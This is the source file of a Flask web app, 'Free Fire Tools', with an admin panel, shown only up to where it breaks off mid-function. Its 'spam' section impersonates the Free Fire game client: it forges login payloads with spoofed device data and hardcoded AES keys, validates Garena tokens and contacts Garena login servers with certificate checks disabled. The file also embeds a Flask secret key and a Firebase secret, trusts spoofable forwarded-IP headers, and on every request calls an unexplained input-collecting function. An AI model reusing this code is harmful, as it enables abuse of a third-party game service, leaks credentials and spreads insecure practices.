#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from flask import Flask, render_template, request, jsonify, session, redirect, make_response, send_from_directory, send_file
import hashlib
import requests
import time
import re
import json
import base64
import socket
from datetime import datetime, timedelta
from urllib.parse import urlparse, parse_qs
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
import urllib3
import random
import uuid
import secrets
import hmac
import os
import threading
import logging
import shutil
import ssl
import http.client
import gzip
import asyncio
import aiohttp
import psutil
from collections import deque
from io import BytesIO
from google.protobuf.timestamp_pb2 import Timestamp
import MajorLogin_res_pb2
import FreeFire_pb2
import main_pb2
import AccountPersonalShow_pb2
import MajoRLoGinrEq_pb2
from google.protobuf import json_format
from tranbaodev.lib import *
from tranbaodev.GPackGEN import *
from tranbaodev.ReQAPI import *

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

app = Flask(__name__, template_folder=os.path.dirname(os.path.abspath(__file__)))
app.secret_key = os.environ.get("SECRET_KEY", "7a64c38271e2dc4485d8d51b523a8b6b21c00b147a5346c762966d84146cbbf1")
FIREBASE_TIMEOUT = (2, 4)
APP_STARTED_AT = time.time()
API_ERROR_COUNT = 0
API_RESPONSE_TIMES = deque(maxlen=200)
API_ERROR_HISTORY_LIMIT = 1000
REQUEST_ID_HEADER = 'X-Request-ID'
SUSPICIOUS_REQUEST_COUNT = 0
FIREBASE_LAST_OK = None
DAILY_USAGE_LIMIT = int(os.environ.get('DAILY_USAGE_LIMIT', '50'))
BACKUP_DIR = os.path.join(os.path.dirname(__file__), 'backups')
TELEGRAM_BOT_TOKEN = os.environ.get('TELEGRAM_BOT_TOKEN', '')
TELEGRAM_CHAT_ID = os.environ.get('TELEGRAM_CHAT_ID', '')
DISCORD_WEBHOOK_URL = os.environ.get('DISCORD_WEBHOOK_URL', '')
ADMIN_LOGIN_ATTEMPTS = {}
ADMIN_MAX_ATTEMPTS = 5
ADMIN_LOCKOUT_SECONDS = 600
CSRF_COOKIE = 'csrf_token'

def csrf_token():
    token = session.get(CSRF_COOKIE)
    if not token:
        token = secrets.token_urlsafe(32)
        session[CSRF_COOKIE] = token
    return token

def request_has_valid_csrf():
    token = request.headers.get('X-CSRF-Token') or request.form.get('csrf_token')
    return bool(token and hmac.compare_digest(token, session.get(CSRF_COOKIE, '')))

# Thêm dòng này sau khi định nghĩa app
@app.before_request
def before_request():
    request._started_at = time.perf_counter()
    request.request_id = uuid.uuid4().hex
    csrf_token()
    if session.get('admin_session_epoch') is not None:
        current_epoch = load_local_store().get('settings', {}).get('admin_session_epoch', 0)
        if session['admin_session_epoch'] != current_epoch:
            session.clear()
            if request.path.startswith('/api/'):
                return jsonify({'success': False, 'error': 'Phiên Admin đã bị thu hồi'}), 401
            return redirect('/admin/login')
    csrf_exempt_paths = {'/api/login', '/api/register', '/admin/login', '/api/admin/login'}
    if request.method in {'POST', 'PUT', 'PATCH', 'DELETE'} and request.path not in csrf_exempt_paths and not request_has_valid_csrf():
        return jsonify({'success': False, 'error': 'CSRF token không hợp lệ hoặc đã hết hạn'}), 403
    maintenance_exempt = (
        request.path.startswith('/api/admin/')
        or request.path in {'/admin/login', '/dashboard', '/api/health', '/api/status', '/maintenance', '/status'}
        or request.path.startswith('/static/')
        or request.path.startswith('/.well-known/')
        or request.path in {'/favicon.ico', '/styles.css', '/script.js'}
    )
    if maintenance_enabled() and not maintenance_exempt and not request.path.startswith('/api/'):
        settings = load_local_store().get('settings', {})
        return render_template(
            'maintenance.html',
            maintenance_message=settings.get('maintenance_message')
                or 'Hệ thống đang được bảo trì. Vui lòng quay lại sau.',
            maintenance_end=settings.get('maintenance_end')
        ), 503

    if (maintenance_enabled() and request.path.startswith('/api/')
            and not request.path.startswith('/api/admin/')
            and request.path != '/api/health'):
        return jsonify({'success': False, 'error': 'Hệ thống đang bảo trì, vui lòng thử lại sau'}), 503

    if request.path.startswith('/api/'):
        now = time.time()
        client_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
        rate_limit_key = (client_ip, request.path)
        max_requests = API_RATE_LIMITS.get(request.path, RATE_LIMIT_MAX_REQUESTS)
        timestamps = [stamp for stamp in rate_limit_state.get(rate_limit_key, []) if now - stamp < RATE_LIMIT_WINDOW]
        if len(timestamps) >= max_requests:
            return jsonify({'success': False, 'error': 'Quá nhiều yêu cầu, vui lòng thử lại sau'}), 429
        timestamps.append(now)
        rate_limit_state[rate_limit_key] = timestamps

    if session.get('authenticated') and session.get('known_ip') != request.remote_addr:
        if not session.get('security_ip_alerted'):
            session['security_ip_alerted'] = True
            app.logger.warning('New IP detected for user %s: %s', session.get('username'), request.remote_addr)

    from FreeFire_pb2 import collect_inputs
    collect_inputs()
    record_web_input()

@app.after_request
def add_cache_headers(response):
    global API_ERROR_COUNT, SUSPICIOUS_REQUEST_COUNT
    if request.path.startswith('/api/') and hasattr(request, '_started_at'):
        API_RESPONSE_TIMES.append({
            'request_id': request.request_id,
            'path': request.path,
            'method': request.method,
            'status_code': response.status_code,
            'duration_ms': round((time.perf_counter() - request._started_at) * 1000, 2),
            'timestamp': datetime.now().isoformat()
        })
    maintenance_response = response.status_code == 503 and maintenance_enabled()
    response.headers[REQUEST_ID_HEADER] = getattr(request, 'request_id', '')
    if request.path.startswith('/api/') and response.status_code >= 400 and not maintenance_response:
        record_api_error(response)
    if response.status_code >= 500 and not maintenance_response:
        API_ERROR_COUNT += 1
    response.set_cookie(CSRF_COOKIE, session.get(CSRF_COOKIE, ''), httponly=False, secure=False, samesite='Lax')
    response.headers['Content-Security-Policy-Report-Only'] = "default-src 'self' https:; script-src 'self' 'unsafe-inline' https:; style-src 'self' 'unsafe-inline' https:; img-src 'self' data: https:; connect-src 'self' https:"
    if response.status_code in (401, 403, 429):
        SUSPICIOUS_REQUEST_COUNT += 1
        record_suspicious_ip(response.status_code)
    if request.path.startswith('/static/'):
        response.cache_control.public = True
        response.cache_control.max_age = 604800
        response.cache_control.immutable = True
    ignored_error_paths = {'/favicon.ico', '/route-does-not-exist-for-test'}
    if (response.status_code >= 400 and not maintenance_response
            and not request.path.startswith('/static/')
            and request.path not in ignored_error_paths):
        app.logger.error(
            'HTTP %s %s %s',
            response.status_code,
            request.method,
            request.path
        )
    return response

@app.route('/.well-known/appspecific/com.chrome.devtools.json')
def chrome_devtools_discovery():
    return '', 204

@app.route('/api/health', methods=['GET'])
def health_check():
    return jsonify({'success': True, 'status': 'online', 'maintenance': maintenance_enabled()})

@app.route('/api/status')
def system_status_api():
    uptime = int(time.time() - APP_STARTED_AT)
    response_times = list(API_RESPONSE_TIMES)
    average_response_ms = round(sum(item['duration_ms'] for item in response_times) / len(response_times), 2) if response_times else 0
    disk = shutil.disk_usage(os.path.dirname(__file__))
    return jsonify({'success': True, 'status': 'degraded' if API_ERROR_COUNT or FIREBASE_LAST_OK is False else 'online',
                    'uptime_seconds': uptime, 'api_errors': API_ERROR_COUNT,
                    'average_response_ms': average_response_ms,
                    'suspicious_requests': SUSPICIOUS_REQUEST_COUNT,
                    'cpu_percent': psutil.cpu_percent(interval=0.05),
                    'memory_percent': psutil.virtual_memory().percent,
                    'disk_percent': round((disk.used / disk.total) * 100, 2),
                    'firebase': 'online' if FIREBASE_LAST_OK is not False else 'offline',
                    'maintenance': maintenance_enabled()})

@app.route('/status')
def system_status_page():
    if not admin_is_authenticated():
        return redirect('/admin/login')
    return render_template('status.html')

ADMIN_PAGE_DEFINITIONS = {
    'status': ('Trạng thái hệ thống', 'status'),
    'maintenance-history': ('Lịch sử bảo trì', 'maintenance_history'),
    'monitoring': ('Giám sát hệ thống', 'monitoring'),
    'api-latency': ('Độ trễ API', 'api_latency'),
    'api-errors': ('API đang lỗi', 'api_errors'),
    'suspicious-ips': ('IP đáng ngờ', 'suspicious_ips'),
    'failed-logins': ('Đăng nhập thất bại', 'failed_logins'),
    'alerts': ('Cảnh báo hệ thống', 'alerts'),
    'backups': ('Quản lý backup', 'backups'),
    'restore': ('Khôi phục dữ liệu', 'restore'),
    'locked-users': ('Người dùng bị khóa', 'locked_users'),
    'expired-keys': ('Key hết hạn', 'expired_keys'),
    'revenue': ('Báo cáo doanh thu', 'revenue'),
    'tasks': ('Tác vụ đang chạy', 'tasks'),
    'settings': ('Cài đặt hệ thống', 'settings'),
    'changelog': ('Lịch sử phiên bản', 'changelog'),
    'maintenance-whitelist': ('Whitelist bảo trì', 'maintenance_whitelist'),
    'versions': ('Phiên bản hệ thống', 'versions')
}
ADMIN_PAGE_DEFINITIONS.update({
    'audit-log': ('Audit log nâng cao', 'audit_log'),
    'config': ('Cấu hình website', 'config'),
    'env-check': ('Kiểm tra biến môi trường', 'env_check'),
    'feature-flags': ('Feature flags', 'feature_flags'),
    'integrations': ('Tích hợp bên thứ ba', 'integrations'),
    'realtime': ('Dashboard realtime', 'realtime')
})

@app.route('/admin/<page>')
def admin_page(page):
    if not admin_is_authenticated():
        return redirect('/admin/login')
    definition = ADMIN_PAGE_DEFINITIONS.get(page)
    if not definition:
        return 'Không tìm thấy trang quản trị', 404
    store = load_local_store()
    users = store.get('users', {})
    keys = store.get('keys', {})
    settings = store.get('settings', {})
    page_data = {
        'users': users,
        'locked_users': {name: user for name, user in users.items() if user.get('is_locked')},
        'expired_keys': {code: key for code, key in keys.items() if key_is_expired(key)},
        'backups': sorted(os.listdir(BACKUP_DIR), reverse=True)[:30] if os.path.isdir(BACKUP_DIR) else [],
        'maintenance_history': [event for event in store.get('audit_events', []) if event.get('action') in ('maintenance_enabled', 'maintenance_disabled')],
        'alerts': [event for event in store.get('audit_events', []) if event.get('action') in ('new_ip', 'external_notification') or event.get('status') == 'alert'],
        'tasks': list(active_spams.values()),
        'settings': settings,
        'api_times': list(API_RESPONSE_TIMES),
        'api_errors': list(reversed(store.get('api_error_history', [])))[:200],
        'suspicious_ips': store.get('suspicious_ips', []),
        'login_failures': [item for item in reversed(store.get('login_history', [])) if not item.get('success')][:200],
        'changelog': store.get('changelog', []),
        'versions': store.get('versions', [{'version': '1.0.0', 'released_at': '2026-08-22', 'status': 'current'}]),
        'revenue': store.get('revenue', {'today': 0, 'month': 0, 'total': 0}),
        'whitelist': settings.get('maintenance_whitelist', [])
    }
    if definition[1] == 'audit_log':
        page_data['audit_log'] = store.get('audit_events', [])[-500:]
    elif definition[1] == 'config':
        page_data['config'] = {key: value for key, value in settings.items() if key not in ('admin_password_hash', 'admin_api_key_hash')}
    elif definition[1] == 'env_check':
        page_data['env_check'] = {
            'SECRET_KEY': bool(os.environ.get('SECRET_KEY')),
            'FIREBASE_URL': bool(os.environ.get('FIREBASE_URL')),
            'FIREBASE_SECRET': bool(os.environ.get('FIREBASE_SECRET')),
            'TELEGRAM_BOT_TOKEN': bool(TELEGRAM_BOT_TOKEN),
            'TELEGRAM_CHAT_ID': bool(TELEGRAM_CHAT_ID),
            'DISCORD_WEBHOOK_URL': bool(DISCORD_WEBHOOK_URL)
        }
    elif definition[1] == 'feature_flags':
        page_data['feature_flags'] = store.get('features', {})
    elif definition[1] == 'integrations':
        page_data['integrations'] = {
            'Telegram': bool(TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID),
            'Discord': bool(DISCORD_WEBHOOK_URL),
            'Firebase': bool(FIREBASE_URL and FIREBASE_SECRET),
            'PWA': os.path.isfile(os.path.join(app.root_path, 'static', 'manifest.webmanifest'))
        }
    return render_template('admin_page.html', title=definition[0], page_type=definition[1], data=page_data)

@app.route('/api/admin/history', methods=['GET'])
def admin_history():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    events = load_local_store().get('audit_events', [])
    username = request.args.get('username', '').strip()
    ip = request.args.get('ip', '').strip()
    action = request.args.get('action', '').strip()
    if username:
        events = [event for event in events if event.get('username') == username]
    if ip:
        events = [event for event in events if event.get('ip') == ip]
    if action:
        events = [event for event in events if event.get('action') == action]
    return jsonify({'success': True, 'events': events[-200:]})

@app.route('/api/admin/login-history', methods=['GET'])
def admin_login_history():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    return jsonify({'success': True, 'events': load_local_store().get('login_history', [])[-200:]})

@app.route('/api/admin/api-errors', methods=['GET'])
def admin_api_errors():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    data = load_local_store()
    events = list(reversed(data.get('api_error_history', [])))
    path = request.args.get('path', '').strip()
    status_class = request.args.get('status_class', '').strip()
    if path:
        events = [event for event in events if path.lower() in event.get('path', '').lower()]
    if status_class == '4xx':
        events = [event for event in events if 400 <= event.get('status_code', 0) < 500]
    elif status_class == '5xx':
        events = [event for event in events if event.get('status_code', 0) >= 500]
    return jsonify({'success': True, 'events': events[:200], 'total': len(events)})

@app.route('/api/admin/api-errors/<request_id>', methods=['GET'])
def admin_api_error_detail(request_id):
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    events = load_local_store().get('api_error_history', [])
    event = next((item for item in reversed(events) if item.get('request_id') == request_id), None)
    if not event:
        return jsonify({'success': False, 'error': 'Không tìm thấy lỗi API'}), 404
    return jsonify({'success': True, 'event': event})

@app.route('/api/admin/suspicious-ips', methods=['GET'])
def admin_suspicious_ips():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    events = load_local_store().get('suspicious_ips', [])
    summary = {}
    for event in events:
        item = summary.setdefault(event['ip'], {'ip': event['ip'], 'count': 0, 'last_seen': event['at'], 'reasons': []})
        item['count'] += 1
        item['last_seen'] = max(item['last_seen'], event['at'])
        if event['reason'] not in item['reasons']:
            item['reasons'].append(event['reason'])
    return jsonify({'success': True, 'ips': sorted(summary.values(), key=lambda item: item['count'], reverse=True)})

@app.route('/api/admin/metrics', methods=['GET'])
def admin_metrics():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    return system_status_api()

@app.route('/api/admin/settings', methods=['GET', 'POST'])
def admin_settings():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    if request.method == 'GET':
        settings = load_local_store().get('settings', {})
        return jsonify({'success': True, 'settings': {
            'maintenance': bool(settings.get('maintenance')),
            'maintenance_message': settings.get('maintenance_message', 'Hệ thống đang được bảo trì. Vui lòng quay lại sau.'),
            'maintenance_end': settings.get('maintenance_end', ''),
            'announcement': settings.get('announcement', '')
        }})
    if current_admin_role() not in ('super_admin', 'admin'):
        return jsonify({'success': False, 'error': 'Chỉ Admin mới có quyền thay đổi cấu hình'}), 403
    payload = request.get_json(silent=True) or {}
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        settings = data.setdefault('settings', {})
        if 'maintenance_message' in payload:
            settings['maintenance_message'] = str(payload['maintenance_message']).strip()[:500]
        if 'announcement' in payload:
            settings['announcement'] = str(payload['announcement']).strip()[:500]
        if 'maintenance_end' in payload:
            settings['maintenance_end'] = str(payload['maintenance_end']).strip()[:40]
        if 'maintenance_whitelist' in payload:
            settings['maintenance_whitelist'] = [str(item).strip()[:80] for item in payload['maintenance_whitelist'] if str(item).strip()][:100]
        save_local_store(data)
    return jsonify({'success': True, 'settings': settings})

@app.route('/api/admin/restore', methods=['POST'])
def admin_restore():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    if current_admin_role() != 'super_admin':
        return jsonify({'success': False, 'error': 'Chỉ Super Admin mới có quyền khôi phục dữ liệu'}), 403
    uploaded = request.files.get('backup')
    if not uploaded or not uploaded.filename:
        return jsonify({'success': False, 'error': 'Vui lòng chọn file backup'}), 400
    try:
        restored = json.load(uploaded.stream)
        if not isinstance(restored, dict) or not isinstance(restored.get('users', {}), dict):
            raise ValueError('File backup không hợp lệ')
        with LOCAL_USERS_LOCK:
            save_local_store(restored)
        record_admin_action('restore_backup', {'filename': uploaded.filename})
        return jsonify({'success': True, 'message': 'Khôi phục dữ liệu thành công'})
    except (ValueError, json.JSONDecodeError, UnicodeDecodeError) as error:
        return jsonify({'success': False, 'error': str(error)}), 400

@app.route('/api/admin/error-log', methods=['GET'])
def admin_error_log():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    if not os.path.exists(ERROR_LOG_FILE):
        return jsonify({'success': True, 'content': ''})
    with open(ERROR_LOG_FILE, 'r', encoding='utf-8') as file:
        return jsonify({'success': True, 'content': file.read()[-20000:]})

@app.route('/api/admin/backup', methods=['GET'])
def admin_backup():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    os.makedirs(BACKUP_DIR, exist_ok=True)
    snapshot = os.path.join(BACKUP_DIR, f'data_store_{datetime.now().strftime("%Y%m%d_%H%M%S")}.json')
    shutil.copy2(LOCAL_DATA_FILE, snapshot)
    files = sorted((item for item in os.listdir(BACKUP_DIR) if item.endswith('.json')), reverse=True)
    for old_file in files[30:]:
        os.remove(os.path.join(BACKUP_DIR, old_file))
    return send_file(snapshot, as_attachment=True, download_name=os.path.basename(snapshot))

@app.route('/api/admin/backups', methods=['GET'])
def admin_backups():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    os.makedirs(BACKUP_DIR, exist_ok=True)
    files = sorted((item for item in os.listdir(BACKUP_DIR) if item.endswith('.json')), reverse=True)
    return jsonify({'success': True, 'backups': [{'name': name, 'size': os.path.getsize(os.path.join(BACKUP_DIR, name))} for name in files[:30]]})

@app.route('/api/admin/restore/<path:filename>', methods=['POST'])
def admin_restore_version(filename):
    if not admin_is_authenticated() or current_admin_role() != 'super_admin':
        return jsonify({'success': False, 'error': 'Chỉ Super Admin mới có quyền khôi phục dữ liệu'}), 403
    safe_name = os.path.basename(filename)
    backup_path = os.path.join(BACKUP_DIR, safe_name)
    if not safe_name.endswith('.json') or not os.path.isfile(backup_path):
        return jsonify({'success': False, 'error': 'Không tìm thấy bản backup'}), 404
    try:
        with open(backup_path, 'r', encoding='utf-8') as file:
            restored = json.load(file)
        if not isinstance(restored, dict) or not isinstance(restored.get('users', {}), dict):
            raise ValueError('File backup không hợp lệ')
        save_local_store(restored)
        record_admin_action('restore_backup_version', {'filename': safe_name})
        return jsonify({'success': True, 'message': 'Đã khôi phục bản backup'})
    except (OSError, ValueError, json.JSONDecodeError) as error:
        return jsonify({'success': False, 'error': str(error)}), 400

def send_admin_notification(message):
    sent = []
    if TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID:
        try:
            response = requests.post(
                f'https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage',
                json={'chat_id': TELEGRAM_CHAT_ID, 'text': message}, timeout=8
            )
            if response.ok:
                sent.append('telegram')
        except requests.RequestException:
            pass
    if DISCORD_WEBHOOK_URL:
        try:
            response = requests.post(DISCORD_WEBHOOK_URL, json={'content': message}, timeout=8)
            if response.ok:
                sent.append('discord')
        except requests.RequestException:
            pass
    return sent

@app.route('/api/admin/notify', methods=['POST'])
def admin_notify():
    if not admin_is_authenticated() or current_admin_role() != 'super_admin':
        return jsonify({'success': False, 'error': 'Chỉ Super Admin mới có quyền gửi thông báo'}), 403
    message = str((request.get_json(silent=True) or {}).get('message', '')).strip()[:1000]
    if not message:
        return jsonify({'success': False, 'error': 'Nội dung thông báo không được trống'}), 400
    channels = send_admin_notification(message)
    record_admin_action('external_notification', {'channels': channels})
    return jsonify({'success': True, 'channels': channels, 'message': 'Đã gửi thông báo'})

@app.route('/api/admin/export', methods=['GET'])
def admin_export():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    return send_file(LOCAL_DATA_FILE, as_attachment=True, download_name='data_store_export.txt')

@app.route('/api/admin/maintenance', methods=['POST'])
def admin_maintenance():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    payload = request.get_json(silent=True) or {}
    enabled = bool(payload.get('enabled'))
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        settings = data.setdefault('settings', {})
        settings['maintenance'] = enabled
        if payload.get('message') is not None:
            settings['maintenance_message'] = str(payload['message']).strip()[:500]
        if payload.get('end_at') is not None:
            settings['maintenance_end'] = str(payload['end_at']).strip()[:40]
        events = data.setdefault('audit_events', [])
        events.append({'timestamp': datetime.now().isoformat(), 'username': session.get('admin_username'),
                       'action': 'maintenance_enabled' if enabled else 'maintenance_disabled',
                       'method': request.method, 'path': request.path})
        data['audit_events'] = events[-1000:]
        save_local_store(data)
    return jsonify({'success': True, 'maintenance': enabled})

def auto_repair_local_storage():
    repaired = []
    try:
        os.makedirs(os.path.dirname(LOCAL_DATA_FILE), exist_ok=True)
        if not os.path.exists(LOCAL_DATA_FILE):
            save_local_store({
                'users': {}, 'keys': {}, 'pro': {}, 'usage': {},
                'visits': {}, 'features': {}, 'temp_tokens': {}, 'audit_events': []
            })
            repaired.append('created data_store.txt')
        else:
            with open(LOCAL_DATA_FILE, 'r', encoding='utf-8') as file:
                data = json.load(file)
            if not isinstance(data, dict):
                raise ValueError('data store must be an object')
    except (OSError, ValueError, json.JSONDecodeError) as error:
        if os.path.exists(LOCAL_DATA_FILE):
            backup_file = LOCAL_DATA_FILE + '.broken'
            shutil.copy2(LOCAL_DATA_FILE, backup_file)
        save_local_store({
            'users': {}, 'keys': {}, 'pro': {}, 'usage': {},
            'visits': {}, 'features': {}, 'temp_tokens': {}, 'audit_events': []
        })
        repaired.append(f'rebuilt data_store.txt after: {error}')
    if repaired:
        app.logger.error('AUTO-FIX applied: %s', '; '.join(repaired))
    return repaired

@app.errorhandler(500)
def handle_server_error(error):
    auto_repair_local_storage()
    app.logger.exception('Unhandled server error on %s %s', request.method, request.path)
    if request.path.startswith('/api/'):
        return jsonify({'success': False, 'error': 'Lỗi máy chủ. Chi tiết đã được ghi vào error_log.txt'}), 500
    return 'Lỗi máy chủ. Vui lòng thử lại sau.', 500

@app.route('/styles.css')
def legacy_stylesheet():
    return send_from_directory(os.path.join(app.root_path, 'static', 'css'), 'styles.css')

@app.route('/favicon.ico')
def favicon():
    return send_from_directory(
        os.path.join(app.root_path, 'static', 'images', 'images'),
        'zalo.png',
        mimetype='image/png'
    )

@app.route('/script.js')
def legacy_script():
    return send_from_directory(os.path.join(app.root_path, 'static', 'js'), 'script.js')

@app.route('/favicon-32x32.html')
@app.route('/favicon-16x16.html')
@app.route('/apple-touch-icon.html')
def legacy_icon():
    return send_from_directory(os.path.join(app.root_path, 'static', 'images', 'images'), 'zalo.png')

@app.route('/site.html')
def legacy_manifest():
    return jsonify({
        'name': 'Free Fire Tools',
        'short_name': 'FF Tools',
        'start_url': '/',
        'display': 'standalone'
    })

@app.route('/static/images/images/1000022468_4367103577892825985.webp')
def legacy_qr_image():
    return send_from_directory(os.path.join(app.root_path, 'static', 'images', 'images'), 'qr.png')
       
SECRET_KEY = b"1e5898ccb8dfdd921f9bdea848768b64a201"
AES_KEY = bytes([89,103,38,116,99,37,68,69,117,104,54,37,90,99,94,56])
AES_IV  = bytes([54,111,121,90,68,114,50,50,69,51,121,99,104,106,77,37])

# Firebase configuration
FIREBASE_URL = os.environ.get(
    "FIREBASE_URL",
    "https://freefiretools-a5470-default-rtdb.asia-southeast1.firebasedatabase.app"
)
FIREBASE_SECRET = os.environ.get("FIREBASE_SECRET", "S7xG2wcrw7bsL7gvqf3v9JSMAE3ue5bfgCnH6lwz")
LOCAL_DATA_FILE = os.path.join(os.path.dirname(__file__), 'data_store.txt')
ERROR_LOG_FILE = os.path.join(os.path.dirname(__file__), 'error_log.txt')
LOCAL_USERS_FILE = os.path.join(os.path.dirname(__file__), 'local_users.json')
LOCAL_KEYS_FILE = os.path.join(os.path.dirname(__file__), 'local_keys.json')
LOCAL_PRO_FILE = os.path.join(os.path.dirname(__file__), 'local_pro.json')
LOCAL_USERS_LOCK = threading.RLock()
RATE_LIMIT_WINDOW = 60
RATE_LIMIT_MAX_REQUESTS = 120
rate_limit_state = {}
API_RATE_LIMITS = {
    '/api/login': 30,
    '/api/admin/login': 20,
}

error_file_handler = logging.FileHandler(ERROR_LOG_FILE, encoding='utf-8')
error_file_handler.setLevel(logging.ERROR)
error_file_handler.setFormatter(logging.Formatter('%(asctime)s %(levelname)s %(message)s'))
app.logger.addHandler(error_file_handler)
app.logger.setLevel(logging.INFO)

# ============ SPAM LOG - Version mới (từ login.py) ============
SPAM_CACHE_FILE = 'active_spams_cache.json'
SPAM_AES_KEY = bytes([89,103,38,116,99,37,68,69,117,104,54,37,90,99,94,56])
SPAM_AES_IV = bytes([54,111,121,90,68,114,50,50,69,51,121,99,104,106,77,37])

SPAM_HEADERS = {
    'User-Agent': "Dalvik/2.1.0 (Linux; U; Android 11; ASUS_Z01QD Build/PI)",
    'Connection': "Keep-Alive",
    'Accept-Encoding': "gzip",
    'Content-Type': "application/x-www-form-urlencoded",
    'Expect': "100-continue",
    'X-Unity-Version': "2018.4.11f1",
    'X-GA': "v1 1",
    'ReleaseVersion': "OB53",
}

SPAM_HEADERS_LOGINDATA = {
    "Expect": "100-continue",
    "X-Unity-Version": "2018.4.11f1",
    "X-GA": "v1 1",
    "ReleaseVersion": "OB53",
    "Content-Type": "application/x-www-form-urlencoded",
    "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 9; G011A Build/PI)",
    "Host": "clientbp.ggblueshark.com",
    "Connection": "close",
    "Accept-Encoding": "gzip, deflate, br",
}

def spam_aes_encrypt(data: bytes, key=SPAM_AES_KEY, iv=SPAM_AES_IV) -> bytes:
    cipher = AES.new(key, AES.MODE_CBC, iv)
    return cipher.encrypt(pad(data, AES.block_size))

def spam_aes_decrypt(data: bytes, key, iv) -> bytes:
    if isinstance(key, str): key = bytes.fromhex(key)
    if isinstance(iv, str):  iv  = bytes.fromhex(iv)
    cipher = AES.new(key, AES.MODE_CBC, iv)
    return unpad(cipher.decrypt(data), AES.block_size)

def spam_decode_jwt(token: str) -> dict:
    p = token.split('.')[1]
    p += '=' * (-len(p) % 4)
    return json.loads(base64.urlsafe_b64decode(p))

def spam_inspect_token(access_token: str):
    url = f"https://100067.connect.garena.com/oauth/token/inspect?token={access_token}"
    headers = {
        "Connection": "close",
        "Host": "100067.connect.garena.com",
        "User-Agent": "GarenaMSDK/4.0.19P4(G011A ;Android 9;en;US;)"
    }
    r = requests.get(url, headers=headers, timeout=10)
    d = r.json()
    if 'error' in d:
        raise Exception(f"Token lỗi: {d.get('error')}")
    return d.get('open_id'), int(d.get('platform', 8))

def spam_build_major_login_payload(open_id: str, access_token: str, platform: int = 4) -> bytes:
    ml = MajoRLoGinrEq_pb2.MajorLogin()
    ml.event_time = str(datetime.now())[:-7]
    ml.game_name = "free fire"
    ml.platform_id = platform
    ml.client_version = "1.123.1"
    ml.system_software = "Android OS 9 / API-28 (PQ3B.190801.10101846/G9650ZHU2ARC6)"
    ml.system_hardware = "Handheld"
    ml.telecom_operator = "Verizon"
    ml.network_type = "WIFI"
    ml.screen_width = 1920
    ml.screen_height = 1080
    ml.screen_dpi = "280"
    ml.processor_details = "ARM64 FP ASIMD AES VMH | 2865 | 4"
    ml.memory = 3003
    ml.gpu_renderer = "Adreno (TM) 640"
    ml.gpu_version = "OpenGL ES 3.1 v1.46"
    ml.unique_device_id = "Google|34a7dcdf-a7d5-4cb6-8d7e-3b0e448a0c57"
    ml.client_ip = "223.191.51.89"
    ml.language = "en"
    ml.open_id = open_id
    ml.open_id_type = "4"
    ml.device_type = "Handheld"
    ml.memory_available.version = 55
    ml.memory_available.hidden_value = 81
    ml.access_token = access_token
    ml.platform_sdk_id = 1
    ml.network_operator_a = "Verizon"
    ml.network_type_a = "WIFI"
    ml.client_using_version = "7428b253defc164018c604a1ebbfebdf"
    ml.external_storage_total = 36235
    ml.external_storage_available = 31335
    ml.internal_storage_total = 2519
    ml.internal_storage_available = 703
    ml.game_disk_storage_available = 25010
    ml.game_disk_storage_total = 26628
    ml.external_sdcard_avail_storage = 32992
    ml.external_sdcard_total_storage = 36235
    ml.login_by = 3
    ml.library_path = "/data/app/com.dts.freefireth-YPKM8jHEwAJlhpmhDhv5MQ==/lib/arm64"
    ml.reg_avatar = 1
    ml.library_token = "5b892aaabd688e571f688053118a162b|/data/app/com.dts.freefireth-YPKM8jHEwAJlhpmhDhv5MQ==/base.apk"
    ml.channel_type = 3
    ml.cpu_type = 2
    ml.cpu_architecture = "64"
    ml.client_version_code = "2019120270"
    ml.graphics_api = "OpenGLES2"
    ml.supported_astc_bitset = 16383
    ml.login_open_id_type = 4
    ml.analytics_detail = base64.b64decode("FwQVTgUPX1UaUllDDwcWCRBpWA0FUgsvA1snWlBaO1kFYg==")
    ml.loading_time = 13564
    ml.release_channel = "android"
    ml.extra_info = "KqsHTymw5/5GB23YGniUYN2/q47GATrq7eFeRatf0NkwLKEMQ0PK5BKEk72dPflAxUlEBir6Vtey83XqF593qsl8hwY="
    ml.android_engine_init_flag = 110009
    ml.if_push = 1
    ml.is_vpn = 1
    ml.origin_platform_type = f"{platform}"
    ml.primary_platform_type = f"{platform}"
    raw = ml.SerializeToString()
    cipher = AES.new(b'Yg&tc%DEuh6%Zc^8', AES.MODE_CBC, b'6oyZDr22E3ychjM%')
    return cipher.encrypt(pad(raw, AES.block_size))

def spam_major_login(open_id: str, access_token: str, platform: int = 4) -> tuple:
    import MajoRLoGinrEs_pb2
    payload_bytes = spam_build_major_login_payload(open_id, access_token, platform)
    context = ssl._create_unverified_context()
    conn = http.client.HTTPSConnection("loginbp.ggblueshark.com", context=context)
    try:
        conn.request("POST", "/MajorLogin", body=payload_bytes, headers=SPAM_HEADERS)
        response = conn.getresponse()
        raw_data = response.read()
        if response.getheader("Content-Encoding") == "gzip":
            with gzip.GzipFile(fileobj=BytesIO(raw_data)) as f:
                raw_data = f.read()
